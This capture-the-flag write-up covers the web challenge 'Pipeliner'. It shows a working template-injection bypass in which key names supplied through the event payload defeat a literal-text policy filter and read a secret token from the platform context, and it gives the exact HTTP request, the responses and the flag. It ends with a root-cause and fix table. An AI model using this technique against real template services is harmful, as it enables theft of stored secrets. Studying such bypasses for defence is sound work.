# Pipeliner — Write-up

- **Flag:** BlackHatIndia{templates_trust_payloads_too_much_f15df6af}
- **Category:** Web (template injection / policy-filter bypass via computed indices)
- **Target:** https://l-cb0a36e909754717-8080.cb917a97.tb7.in

## 1. Recon

Pipeliner is a serverless “notify-render” function. It turns event payloads into customer notifications using its own template DSL, guarded by a policy filter.

The landing page documents the invocation endpoint and DSL:

- POST /2015-03-31/functions/notify-render/invocations accepts a body containing a template.
- Template variables include event (the entire invocation body), ctx (platform context), and data (decoded payload).
- The DSL supports {name}, {name.key}, {name[key]}, {list[0]}, and computed indices such as {ctx[{event[key]}]} — “the key may be produced from any other field.”
- Templates with dunder/private syntax, imports, or globals are rejected. Since policy v4, a template may not name a protected context key literally.

The operator console at /debug/keys leaks the context schema:

~~~json
{
  "context_schema": {
    "REGION": "<redacted>",
    "STAGE": "<redacted>",
    "SECRETS": {
      "internal": {"flag_vault_token": "<redacted>", "audit_sink": "<redacted>"},
      "payments": {"gateway_key": "<redacted>", "webhook_secret": "<redacted>"},
      "smtp": {"password": "<redacted>"}
    }
  }
}
~~~

The target is ctx.SECRETS.internal.flag_vault_token.

## 2. The filter is purely lexical

Direct access is blocked because protected key names appear literally in the template:

~~~json
{"template":"{ctx[SECRETS]}"}
~~~

~~~text
→ {"error":"policy_violation","detail":"...forbids the protected context key 'secrets' appearing literally in a template"}
~~~

~~~json
{"template":"{ctx[SECRETS][internal][flag_vault_token]}"}
~~~

~~~text
→ {"error":"policy_violation","detail":"...'flag_vault_token' appearing literally..."}
~~~

Non-protected keys render normally:

~~~text
{"template":"{ctx[REGION]}"} → "us-east-1"
~~~

The policy scans the template source string. It cannot control where index values come from.

## 3. Bypass — build the key names from the payload

The DSL resolves a computed index from another field at render time:

~~~json
{"template":"{ctx[{event[k]}]}","k":"REGION"}
~~~

This renders us-east-1. The string REGION is in event.k, not in the template. Put forbidden words in the event payload instead of the template, and they never appear literally for the filter to find.

Chaining three computed indices walks the full nested path:

~~~http
POST /2015-03-31/functions/notify-render/invocations
Content-Type: application/json

{
  "template": "{ctx[{event[a]}][{event[b]}][{event[c]}]}",
  "a": "SECRETS",
  "b": "internal",
  "c": "flag_vault_token"
}
~~~

Response:

~~~json
{"rendered":"BlackHatIndia{templates_trust_payloads_too_much_f15df6af}","stage":"prod"}
~~~

A single computed index onto SECRETS returns render_failed because it cannot interpolate a dict. Indexing all the way down to the leaf string confirms the required path.

## 4. Root cause and fix

| Weakness | Fix |
|---|---|
| The policy validates template source text by blocking literal key names, but the engine resolves index names from attacker-controlled payload at render time. | Enforce the access policy at resolution time. Deny protected ctx paths whenever ctx is indexed, regardless of whether the index is literal or computed. |
| Computed indices let the language construct forbidden names dynamically, defeating a lexical blocklist. | Do not rely on string scanning for a powerful template language; gate access on the resolved object path, not surface syntax. |
| /debug/keys exposes the full secret schema publicly. | Remove operator and debug consoles from the public surface. |

**Chain:** leaked context schema → filter blocks only literal key names → computed indices build those names from the event payload → lookup of ctx.SECRETS.internal.flag_vault_token → flag.
